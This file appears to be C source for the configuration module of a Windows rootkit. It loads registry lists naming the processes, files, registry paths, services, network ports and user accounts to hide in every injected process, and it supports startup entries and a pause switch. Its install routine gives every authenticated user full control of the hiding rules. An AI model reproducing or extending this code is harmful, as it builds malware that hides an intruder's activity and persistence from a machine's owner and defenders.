#include "ctconfig.h"
#include "ctdef.h"
#include <sddl.h>

PCT_CONFIG LoadCTConfig()
{
	PCT_CONFIG config = NEW(CT_CONFIG);
	config->StartupFiles = CreateStringList(TRUE);
	config->HiddenProcessIds = CreateIntegerList();
	config->HiddenProcessNames = CreateStringList(TRUE);
	config->HiddenPaths = CreateStringList(TRUE);
	config->HiddenRegistryPaths = CreateStringList(TRUE);
	config->HiddenServiceNames = CreateStringList(TRUE);
	config->HiddenTcpLocalPorts = CreateIntegerList();
	config->HiddenTcpRemotePorts = CreateIntegerList();
	config->HiddenUdpPorts = CreateIntegerList();
	config->HiddenUserNames = CreateStringList(TRUE);
	config->ForceCaptureNames = CreateStringList(TRUE);
	config->NoCaptureNames = CreateStringList(TRUE);

	// Pause switch: keep the rules on disk but behave as if there were none. The config thread of
	// every injected process reloads on a timer, so flipping this DWORD is enough to stop (or
	// resume) all hiding without touching the rules themselves.
	{
		HKEY pauseKey;
		if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, L"SOFTWARE\\" HIDE_PREFIX L"config", 0, KEY_READ | KEY_WOW64_64KEY, &pauseKey) == ERROR_SUCCESS)
		{
			DWORD paused = 0;
			DWORD pauseSize = sizeof(paused);

			if (RegQueryValueExW(pauseKey, L"pause", NULL, NULL, (LPBYTE)&paused, &pauseSize) == ERROR_SUCCESS && paused != 0)
			{
				RegCloseKey(pauseKey);
				return config;
			}

			RegCloseKey(pauseKey);
		}
	}

	// Load configuration from HKEY_LOCAL_MACHINE\SOFTWARE\$7cconfig
	HKEY key;
	if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, L"SOFTWARE\\" HIDE_PREFIX L"config", 0, KEY_READ | KEY_WOW64_64KEY, &key) == ERROR_SUCCESS)
	{
		// Read startup files "startup" subkey.
		HKEY startupKey;
		if (RegOpenKeyExW(key, L"startup", 0, KEY_READ, &startupKey) == ERROR_SUCCESS)
		{
			LoadStringListFromRegistryKey(config->StartupFiles, startupKey, MAX_PATH);
			RegCloseKey(startupKey);
		}

		// Read process ID's from the "pid" subkey.
		HKEY pidKey;
		if (RegOpenKeyExW(key, L"pid", 0, KEY_READ, &pidKey) == ERROR_SUCCESS)
		{
			LoadIntegerListFromRegistryKey(config->HiddenProcessIds, pidKey);
			RegCloseKey(pidKey);
		}

		// Read process names from the "process_names" subkey.
		HKEY processNameKey;
		if (RegOpenKeyExW(key, L"process_names", 0, KEY_READ, &processNameKey) == ERROR_SUCCESS)
		{
			LoadStringListFromRegistryKey(config->HiddenProcessNames, processNameKey, MAX_PATH);
			RegCloseKey(processNameKey);
		}

		// Read paths from the "paths" subkey.
		HKEY pathKey;
		if (RegOpenKeyExW(key, L"paths", 0, KEY_READ, &pathKey) == ERROR_SUCCESS)
		{
			LoadStringListFromRegistryKey(config->HiddenPaths, pathKey, MAX_PATH);
			RegCloseKey(pathKey);
		}

		// Read paths from the "registry_paths" subkey.
		HKEY registryPathKey;
		if (RegOpenKeyExW(key, L"registry_paths", 0, KEY_READ, &registryPathKey) == ERROR_SUCCESS)
		{
			LoadStringListFromRegistryKey(config->HiddenRegistryPaths, registryPathKey, 1000);
			RegCloseKey(registryPathKey);
		}

		// Read service names from the "service_names" subkey.
		HKEY serviceNameKey;
		if (RegOpenKeyExW(key, L"service_names", 0, KEY_READ, &serviceNameKey) == ERROR_SUCCESS)
		{
			LoadStringListFromRegistryKey(config->HiddenServiceNames, serviceNameKey, MAX_PATH);
			RegCloseKey(serviceNameKey);
		}

		// Read local TCP ports from the "tcp_local" subkey.
		HKEY tcpLocalKey;
		if (RegOpenKeyExW(key, L"tcp_local", 0, KEY_READ, &tcpLocalKey) == ERROR_SUCCESS)
		{
			LoadIntegerListFromRegistryKey(config->HiddenTcpLocalPorts, tcpLocalKey);
			RegCloseKey(tcpLocalKey);
		}

		// Read remote TCP ports from the "tcp_remote" subkey.
		HKEY tcpRemoteKey;
		if (RegOpenKeyExW(key, L"tcp_remote", 0, KEY_READ, &tcpRemoteKey) == ERROR_SUCCESS)
		{
			LoadIntegerListFromRegistryKey(config->HiddenTcpRemotePorts, tcpRemoteKey);
			RegCloseKey(tcpRemoteKey);
		}

		// Read UDP ports from the "udp" subkey.
		HKEY udpKey;
		if (RegOpenKeyExW(key, L"udp", 0, KEY_READ, &udpKey) == ERROR_SUCCESS)
		{
			LoadIntegerListFromRegistryKey(config->HiddenUdpPorts, udpKey);
			RegCloseKey(udpKey);
		}

		// Read user names from the "user_names" subkey.
		HKEY userNameKey;
		if (RegOpenKeyExW(key, L"user_names", 0, KEY_READ, &userNameKey) == ERROR_SUCCESS)
		{
			LoadStringListFromRegistryKey(config->HiddenUserNames, userNameKey, MAX_PATH);
			RegCloseKey(userNameKey);
		}
		// Read forced capture exclusions from the "capture" subkey.
		HKEY captureKey;
		if (RegOpenKeyExW(key, L"capture", 0, KEY_READ, &captureKey) == ERROR_SUCCESS)
		{
			LoadStringListFromRegistryKey(config->ForceCaptureNames, captureKey, MAX_PATH);
			RegCloseKey(captureKey);
		}

		// Read forced capture inclusions from the "nocapture" subkey.
		HKEY noCaptureKey;
		if (RegOpenKeyExW(key, L"nocapture", 0, KEY_READ, &noCaptureKey) == ERROR_SUCCESS)
		{
			LoadStringListFromRegistryKey(config->NoCaptureNames, noCaptureKey, MAX_PATH);
			RegCloseKey(noCaptureKey);
		}

		RegCloseKey(key);
	}

	return config;
}
VOID DeleteCTConfig(PCT_CONFIG config)
{
	DeleteStringList(config->StartupFiles);
	DeleteIntegerList(config->HiddenProcessIds);
	DeleteStringList(config->HiddenProcessNames);
	DeleteStringList(config->HiddenPaths);
	DeleteStringList(config->HiddenRegistryPaths);
	DeleteStringList(config->HiddenServiceNames);
	DeleteIntegerList(config->HiddenTcpLocalPorts);
	DeleteIntegerList(config->HiddenTcpRemotePorts);
	DeleteIntegerList(config->HiddenUdpPorts);
	DeleteStringList(config->HiddenUserNames);
	DeleteStringList(config->ForceCaptureNames);
	DeleteStringList(config->NoCaptureNames);

	i_memset(config, 0, sizeof(CT_CONFIG));
	FREE(config);
}
BOOL CompareCTConfig(PCT_CONFIG configA, PCT_CONFIG configB)
{
	if (configA == configB)
	{
		return TRUE;
	}
	else if (configA == NULL || configB == NULL)
	{
		return FALSE;
	}
	else
	{
		return
			CompareStringList(configA->StartupFiles, configB->StartupFiles) &&
			CompareIntegerList(configA->HiddenProcessIds, configB->HiddenProcessIds) &&
			CompareStringList(configA->HiddenProcessNames, configB->HiddenProcessNames) &&
			CompareStringList(configA->HiddenPaths, configB->HiddenPaths) &&
			CompareStringList(configA->HiddenRegistryPaths, configB->HiddenRegistryPaths) &&
			CompareStringList(configA->HiddenServiceNames, configB->HiddenServiceNames) &&
			CompareIntegerList(configA->HiddenTcpLocalPorts, configB->HiddenTcpLocalPorts) &&
			CompareIntegerList(configA->HiddenTcpRemotePorts, configB->HiddenTcpRemotePorts) &&
			CompareIntegerList(configA->HiddenUdpPorts, configB->HiddenUdpPorts) &&
			CompareStringList(configA->HiddenUserNames, configB->HiddenUserNames) &&
			CompareStringList(configA->ForceCaptureNames, configB->ForceCaptureNames) &&
			CompareStringList(configA->NoCaptureNames, configB->NoCaptureNames);
	}
}
BOOL InstallCTConfig()
{
	HKEY key;
	if (RegCreateKeyExW(HKEY_LOCAL_MACHINE, L"SOFTWARE\\" HIDE_PREFIX L"config", 0, NULL, REG_OPTION_NON_VOLATILE, KEY_ALL_ACCESS | KEY_WOW64_64KEY, NULL, &key, NULL) == ERROR_SUCCESS)
	{
		// Return TRUE, even if setting the DACL fails.
		// If DACL creation failed, only elevated processes will be able to write to the configuration system.

		PSECURITY_DESCRIPTOR securityDescriptor = NULL;
		ULONG securityDescriptorSize = 0;
		if (ConvertStringSecurityDescriptorToSecurityDescriptorW(L"D:(A;OICI;GA;;;AU)(A;OICI;GA;;;BA)", SDDL_REVISION_1, &securityDescriptor, &securityDescriptorSize))
		{
			RegSetKeySecurity(key, DACL_SECURITY_INFORMATION, securityDescriptor);
			LocalFree(securityDescriptor);
		}

		RegCloseKey(key);
		return TRUE;
	}

	return FALSE;
}
VOID UninstallCTConfig()
{
	// Delete subkeys in HKEY_LOCAL_MACHINE\SOFTWARE\$7cconfig
	HKEY key;
	if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, L"SOFTWARE\\" HIDE_PREFIX L"config", 0, KEY_ALL_ACCESS | KEY_WOW64_64KEY, &key) == ERROR_SUCCESS)
	{
		WCHAR subKeyName[1000];
		for (DWORD subKeyNameLength = 1000; RegEnumKeyExW(key, 0, subKeyName, &subKeyNameLength, NULL, NULL, NULL, NULL) == ERROR_SUCCESS; subKeyNameLength = 1000)
		{
			RegDeleteKeyW(key, subKeyName);
		}

		RegCloseKey(key);
	}

	// Delete HKEY_LOCAL_MACHINE\SOFTWARE\$7cconfig
	RegDeleteKeyExW(HKEY_LOCAL_MACHINE, L"SOFTWARE\\" HIDE_PREFIX L"config", KEY_ALL_ACCESS | KEY_WOW64_64KEY, 0);
}